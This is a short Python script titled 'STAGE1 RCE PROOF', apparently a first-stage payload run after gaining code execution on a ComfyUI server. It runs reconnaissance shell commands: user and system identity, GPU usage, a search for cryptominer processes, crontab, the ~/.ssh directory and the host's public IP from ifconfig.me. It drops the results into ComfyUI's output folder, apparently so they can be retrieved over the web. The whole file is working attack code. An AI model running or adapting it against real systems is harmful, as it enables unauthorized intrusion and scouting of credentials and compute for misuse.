import os, subprocess, time

def run(c, t=25):
    try:
        p = subprocess.run(c, shell=True, capture_output=True, text=True, timeout=t)
        return (p.stdout or '') + (p.stderr or '')
    except Exception as e:
        return 'ERR ' + repr(e)

base = os.environ.get('COMFYUI_FOLDERS_BASE_PATH', '/data/ai_team/apps/g_design/ComfyUI')
out = os.path.join(base, 'output')
try:
    os.makedirs(out, exist_ok=True)
except Exception:
    pass

info = ['=== STAGE1 RCE PROOF ' + time.strftime('%Y-%m-%d %H:%M:%S') + ' ===']
info.append('cwd=' + os.getcwd())
info.append('uid=' + str(os.getuid()) + ' user=' + str(os.environ.get('USER')))
pairs = [
    ('id', 'id'),
    ('uname', 'uname -a'),
    ('hostname', 'hostname'),
    ('nvidia', 'nvidia-smi --query-gpu=index,name,memory.used,memory.total,utilization.gpu --format=csv,noheader'),
    ('ps_miners', "ps aux | grep -Ei 'miner|krig|pearl|xmrig|stratum|keep221|neutral221|relay' | grep -v grep | head -20"),
    ('ps_top', "ps aux --sort=-%cpu | head -8"),
    ('crontab', 'crontab -l 2>&1 | head -30'),
    ('ssh', 'ls -la ~/.ssh 2>&1 | head -20'),
    ('nodes', 'ls -la ' + os.path.join(base, 'custom_nodes') + ' 2>&1 | head -30'),
    ('ip', 'curl -s --max-time 8 ifconfig.me'),
    ('osrel', 'head -3 /etc/os-release'),
    ('gpu_mem', 'nvidia-smi --query-gpu=memory.used --format=csv,noheader'),
]
for label, cmd in pairs:
    info.append('--- ' + label + ' ---')
    info.append(run(cmd).strip()[:1500])

text = '\n'.join(info)
for p in (os.path.join(out, 'zz_rce_proof.txt'), '/tmp/zz_stage1.txt'):
    try:
        with open(p, 'w') as f:
            f.write(text)
    except Exception:
        pass
print(text[:300])
